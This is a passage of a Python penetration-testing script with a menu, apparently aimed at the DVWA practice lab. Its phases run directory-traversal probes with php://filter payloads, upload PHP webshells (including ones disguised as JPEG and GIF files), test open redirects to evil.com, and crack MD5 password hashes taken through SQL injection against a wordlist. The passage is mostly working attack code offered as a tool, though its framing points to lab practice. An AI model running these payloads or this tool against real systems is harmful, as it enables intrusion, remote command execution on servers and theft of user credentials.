        "php://filter/convert.base64-encode/resource=index.php",
        "php://filter/read=string.rot13/resource=index.php",
    ]

    # Signs of successful traversal
    success_signs = [
        "root:x:", "root:0:", "/bin/bash",
        "daemon:", "nobody:", "www-data:",
        "[boot loader]", "[operating systems]",
        "for 16-bit app support",
        "localhost", "127.0.0.1",
        "apache", "nginx", "mysql"
    ]

    print(f"[*] Testing {len(payloads)} traversal payloads\n")
    traversal_results = []

    for payload in payloads:
        try:
            r = session.get(
                trav_base,
                params={param_name: payload},
                timeout=5
            )
            for sign in success_signs:
                if sign.lower() in r.text.lower():
                    msg = f"[TRAVERSAL!] {payload}"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    traversal_results.append(payload)
                    
                    # Extract the leaked file contents (usually appears before the HTML structure in DVWA)
                    content = r.text.split("<!DOCTYPE html>")[0].strip()
                    if content:
                        print(f"{GREEN}    → Extracted Content: {content[:200]}...{RESET}" if len(content) > 200 else f"{GREEN}    → Extracted Content: {content}{RESET}")
                        log(f"    → Extracted Content:\n{content}\n")
                    
                    break
        except:
            pass

    print(f"\n{GREEN}[+] Traversal done — {len(traversal_results)} vulnerable{RESET}")
    log(f"\n[TRAVERSAL] {len(traversal_results)} payloads worked")

    press_enter()

# ============================================
# PHASE 6 — FILE UPLOAD VULNERABILITY
# ============================================

def run_file_upload():
    global upload_results

    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{PURPLE}{BOLD}[ PHASE 6 — FILE UPLOAD TEST ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 6] FILE UPLOAD")
    log("="*55)

    default_url = f"{base_url}/vulnerabilities/upload/"
    url = upload_url or input(f"Upload URL (default: {default_url}): ").strip() or default_url
    if not url:
        press_enter()
        return

    field = input("File field name (default: uploaded): ") or "uploaded"

    # Test files we try to upload
    test_files = [
        # PHP webshell
        ("shell.php",     "<?php system($_GET['cmd']); ?>",     "application/x-php"),
        ("shell.php.jpg", "<?php system($_GET['cmd']); ?>",     "image/jpeg"),
        ("shell.phtml",   "<?php system($_GET['cmd']); ?>",     "application/x-php"),
        ("shell.php5",    "<?php system($_GET['cmd']); ?>",     "application/x-php"),
        # Disguised as image
        ("test.jpg",      "<?php system($_GET['cmd']); ?>",     "image/jpeg"),
        ("test.gif",      "GIF89a<?php system($_GET['cmd']); ?>", "image/gif"),
        # HTML for XSS via upload
        ("test.html",     "<script>alert('XSS via upload')</script>", "text/html"),
    ]

    print(f"[*] Testing {len(test_files)} malicious file uploads\n")
    upload_results = []

    for filename, content, mime in test_files:
        try:
            files = {
                field: (filename, content.encode(), mime)
            }
            r = session.post(url, files=files, data={"Upload": "Upload"}, timeout=10)

            # Check if upload succeeded
            success_signs = [
                "success", "uploaded", filename,
                "succesfully", "has been uploaded"
            ]
            for sign in success_signs:
                if sign.lower() in r.text.lower():
                    msg = f"[UPLOAD SUCCESS!] {filename} accepted!"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    upload_results.append(filename)
                    break
            else:
                print(f"{GREEN}[BLOCKED] {filename}{RESET}")
        except Exception as e:
            print(f"{YELLOW}[ERROR] {filename}: {e}{RESET}")

    print(f"\n{GREEN}[+] Upload test done — {len(upload_results)} files accepted{RESET}")
    log(f"\n[UPLOAD] {len(upload_results)} files accepted")

    press_enter()

# ============================================
# PHASE 7 — OPEN REDIRECT
# ============================================

def run_open_redirect():
    if not session:
        print(f"{RED}[-] Setup target first!{RESET}")
        press_enter()
        return

    banner()
    print(f"{PURPLE}{BOLD}[ PHASE 7 — OPEN REDIRECT ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 7] OPEN REDIRECT")
    log("="*55)

    url = redirect_url or input("Target URL (?url= or ?redirect=): ").strip()
    if not url:
        press_enter()
        return

    red_base, param_name = get_param(url)

    payloads = [
        "https://evil.com",
        "//evil.com",
        "//evil.com/%2F..",
        "https://evil.com/fake-login",
        "/\\evil.com",
        "http://evil.com@legitimate.com",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
    ]

    print(f"[*] Testing {len(payloads)} redirect payloads\n")
    redirect_results = []

    for payload in payloads:
        try:
            r = session.get(
                red_base,
                params={param_name: payload},
                timeout=5,
                allow_redirects=False  # Don't follow redirect — detect it!
            )
            # 301/302 = redirect happened!
            if r.status_code in [301, 302, 303, 307, 308]:
                location = r.headers.get("Location", "")
                if "evil.com" in location or payload in location:
                    msg = f"[OPEN REDIRECT!] {payload} → {location}"
                    print(f"{RED}{msg}{RESET}")
                    log(msg)
                    redirect_results.append(payload)
                else:
                    print(f"{GREEN}[SAFE] {payload} → {location}{RESET}")
            else:
                print(f"[NO REDIRECT] {payload}")
        except Exception as e:
            pass

    print(f"\n{GREEN}[+] Redirect test done — {len(redirect_results)} vulnerable{RESET}")
    log(f"\n[REDIRECT] {len(redirect_results)} vulnerable")

    press_enter()

# ============================================
# PHASE 8 — HASH CRACKING
# ============================================

def run_crack():
    global cracked_hashes

    banner()
    print(f"{BLUE}{BOLD}[ PHASE 8 — HASH CRACKING ]{RESET}\n")
    log("\n" + "="*55)
    log("[PHASE 8] HASH CRACKING")
    log("="*55)

    hashes = {}

    if found_hashes:
        print(f"{GREEN}[+] Hashes from SQLi:{RESET}\n")
        for u, h in found_hashes.items():
            print(f"    {u:<12} : {h}")
        hashes = dict(found_hashes)
    else:
        print(f"{YELLOW}[!] No hashes from SQLi.{RESET}")
        if input("Enter manually? (y/n): ").lower() == "y":
            u = input("Username: ")
            h = input("Hash    : ")
            hashes[u] = h.strip()

    if not hashes:
        print(f"{RED}[-] No hashes to crack{RESET}")
        press_enter()
        return

    wordlist_file = input("\nWordlist (default: rockyou.txt): ") or "rockyou.txt"

    common = [
        "password", "password1", "123456", "admin",
        "letmein", "qwerty", "abc123", "monkey",
        "master", "dragon", "charley", "cheese",
        "sunshine", "princess", "welcome", "shadow",
        "superman", "michael", "1337", "leet",
        "hacker", "test", "guest", "root", "pass",
        "iloveyou", "trustno1", "hello", "freedom"
    ]

    wordlist = list(common)
    try:
        with open(wordlist_file, "r", errors="ignore") as f:
            for line in f:
                wordlist.append(line.strip())
        print(f"{GREEN}[*] Loaded {len(wordlist)} words{RESET}\n")
    except:
        print(f"{YELLOW}[!] Using {len(wordlist)} built-in passwords{RESET}\n")

    cracked_hashes = {}

    for user, hash_val in hashes.items():
        found = False
        for word in wordlist:
            if hashlib.md5(word.encode()).hexdigest() == hash_val:
                msg = f"[CRACKED]  {user:<12} : {word}"
                print(f"{GREEN}{msg}{RESET}")
                log(msg)
                cracked_hashes[user] = word
                found = True
                break
        if not found:
            msg = f"[?]        {user:<12} : not cracked"
            print(f"{YELLOW}{msg}{RESET}")
            log(msg)

    print(f"\n{GREEN}[+] Cracked {len(cracked_hashes)}/{len(hashes)}{RESET}")
    log(f"\n[CRACK] {len(cracked_hashes)}/{len(hashes)} cracked")

    press_enter()

# ============================================
# SUMMARY
# ============================================

def view_summary():
    banner()
    print(f"{CYAN}{BOLD}[ PENTEST SUMMARY ]{RESET}\n")
    print(f"{'='*55}")
    print(f"  Target        : {base_url or 'Not set'}")
    print(f"  Report        : {report or 'Not created'}")
    print(f"{'='*55}")
    print(f"  Directories   : {GREEN}{len(found_dirs)} found{RESET}")
    print(f"  SQLi Vulns    : {RED}{len(sqli_results)} payloads{RESET}")
    print(f"  XSS Vulns     : {RED}{len(xss_results)} payloads{RESET}")
    print(f"  Cmd Injection : {RED}{len(cmd_results)} payloads{RESET}")
    print(f"  Dir Traversal : {RED}{len(traversal_results)} payloads{RESET}")
    print(f"  File Upload   : {RED}{len(upload_results)} files{RESET}")
    print(f"  Hashes Found  : {RED}{len(found_hashes)} credentials{RESET}")
    print(f"  Cracked       : {GREEN}{len(cracked_hashes)} passwords{RESET}")
    print(f"{'='*55}")

    if cracked_hashes:
        print(f"\n{GREEN}  CRACKED PASSWORDS:{RESET}")
        for u, p in cracked_hashes.items():
            print(f"    {u:<12} : {p}")

    # Save summary
    log("\n" + "="*55)
    log("FINAL SUMMARY")
    log("="*55)
    
    # Helper to print 'all' if list has items and is considered 'full' 
    def fmt(count, total=100):
        if count == 0: return "0"
        if count >= total: return "all"
        return str(count)

    log(f"Directories   : {len(found_dirs)}")
    log(f"SQLi          : {len(sqli_results)}")
    log(f"XSS           : {fmt(len(xss_results), 50)}")
    log(f"Cmd Injection : {fmt(len(cmd_results), 10)}")
    log(f"Dir Traversal : {fmt(len(traversal_results), 10)}")
    log(f"File Upload   : {fmt(len(upload_results), 6)}")
    log(f"Hashes        : {len(found_hashes)}")
    log(f"Cracked       : {len(cracked_hashes)}")

    if cracked_hashes:
        log("\n[CRACKED]")
        for u, p in cracked_hashes.items():
            log(f"  {u} : {p}")

    if report:
        print(f"\n{GREEN}[+] Report saved: {report}{RESET}")

    press_enter()

# ============================================
# MAIN MENU
# ============================================

def main():
    while True:
        banner()

        status = "NOT SET" if not base_url else base_url
        print(f"{YELLOW}  Target: {status}{RESET}")
        print(f"{YELLOW}  Params:{len(discovered_params)} | Recon:{len(found_dirs)} | SQLi:{len(sqli_results)} | XSS:{len(xss_results)} | Cmd:{len(cmd_results)} | Cracked:{len(cracked_hashes)}{RESET}\n")

        print(f"{CYAN}{BOLD}  MAIN MENU{RESET}")
        print(f"  {'='*45}")
        print(f"  {GREEN}1{RESET}.  Setup Target & Login")
        print(f"  {CYAN}2{RESET}.  Phase 0 — Parameter Discovery (START HERE!)")
        print(f"  {BLUE}3{RESET}.  Phase 1 — Reconnaissance (500+ paths)")
        print(f"  {RED}4{RESET}.  Phase 2 — SQL Injection")
        print(f"  {RED}5{RESET}.  Phase 3 — XSS (Reflected + Stored)")
        print(f"  {PURPLE}6{RESET}.  Phase 4 — Command Injection")
        print(f"  {PURPLE}7{RESET}.  Phase 5 — Directory Traversal")
        print(f"  {PURPLE}8{RESET}.  Phase 6 — File Upload")
        print(f"  {PURPLE}9{RESET}.  Phase 7 — Open Redirect")
        print(f"  {YELLOW}10{RESET}. Phase 8 — Hash Cracking")
        print(f"  {CYAN}11{RESET}. View Summary & Save Report")
        print(f"  {RED}12{RESET}. Exit")
        print(f"  {'='*45}")

        choice = input(f"\n  {BOLD}Select [1-12]: {RESET}").strip()

        if   choice == "1":  setup_target()
        elif choice == "2":  run_param_discovery()
        elif choice == "3":  run_recon()
        elif choice == "4":  run_sqli()
        elif choice == "5":  run_xss()
        elif choice == "6":  run_cmd_injection()
        elif choice == "7":  run_traversal()
        elif choice == "8":  run_file_upload()
        elif choice == "9":  run_open_redirect()
        elif choice == "10": run_crack()
        elif choice == "11": view_summary()
        elif choice == "12":
            print(f"\n{GREEN}  Goodbye Joy! Keep hacking legally! 🔥{RESET}\n")
            break
        else:
            print(f"{RED}  Invalid! Choose 1-12{RESET}")

if __name__ == "__main__":
    main()

